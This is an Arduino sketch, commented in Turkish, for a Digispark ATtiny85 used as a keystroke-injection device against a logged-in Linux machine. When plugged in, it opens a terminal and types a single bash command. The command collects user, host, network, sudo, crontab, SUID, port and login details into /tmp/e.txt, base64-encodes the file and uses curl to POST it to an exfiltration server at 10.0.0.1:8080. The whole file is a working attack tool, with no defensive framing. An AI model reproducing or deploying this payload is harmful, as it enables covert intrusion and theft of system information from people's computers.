/*
 * ============================================================
 *  linux_enum_report.ino
 *  Kart : Digispark ATtiny85 (16.5 MHz) / Micronucleus
 *  Hedef: Linux masaüstü / sunucu (oturum açık)
 *
 *  Akış: Ctrl+Alt+T -> terminal ->
 *        keşif raporu -> /tmp/e.txt -> base64 -> POST
 *
 *  Toplananlar:
 *    whoami, id, hostname, uname -a, ip a, /etc/os-release,
 *    sudo -n -l, crontab -l, SUID dosyaları, dinleyen portlar,
 *    son girişler (last -n 10)
 *
 *  Exfil: base64 -w0 /tmp/e.txt | curl -s -X POST --data-binary @- ...
 * ============================================================
 */

#include <DigiKeyboard.h>
#include <avr/pgmspace.h>

/* ---------------- EXFIL SUNUCUSU ---------------- */
#define HOST "10.0.0.1:8080"
#define ID   "enum01"

/* ---------------- AYARLAR ---------------- */
#define STARTUP_WAIT_MS 3000UL
#define KEY_DELAY_MS    8UL
#define PRE_WAIT_MS     1200UL

/* Tek satırlık rapor. ';' ile ayrılmış komutlar sırayla çalışır. */
const char CMD[] PROGMEM =
  "bash -c '{ whoami; id; hostname; uname -a; ip a; cat /etc/os-release; "
  "sudo -n -l 2>&1; crontab -l 2>&1; "
  "find / -perm -4000 -type f 2>/dev/null; "
  "ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null; "
  "last -n 10; } > /tmp/e.txt; "
  "base64 -w0 /tmp/e.txt | curl -s -X POST --data-binary @- "
  "http://" HOST "/u/" ID "'";

static void typeP(const char *s) {
  char c;
  while ((c = (char)pgm_read_byte(s++))) {
    DigiKeyboard.print(c);
    DigiKeyboard.delay(KEY_DELAY_MS);
  }
}

void setup() {
  DigiKeyboard.sendKeyStroke(0);
  DigiKeyboard.delay(STARTUP_WAIT_MS);

  /* Ctrl+Alt+T -> terminal */
  DigiKeyboard.sendKeyStroke(KEY_T, MOD_CONTROL_LEFT | MOD_ALT_LEFT);
  DigiKeyboard.delay(PRE_WAIT_MS);

  typeP(CMD);
  DigiKeyboard.delay(300);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
}

void loop() {
  DigiKeyboard.delay(1000);
}
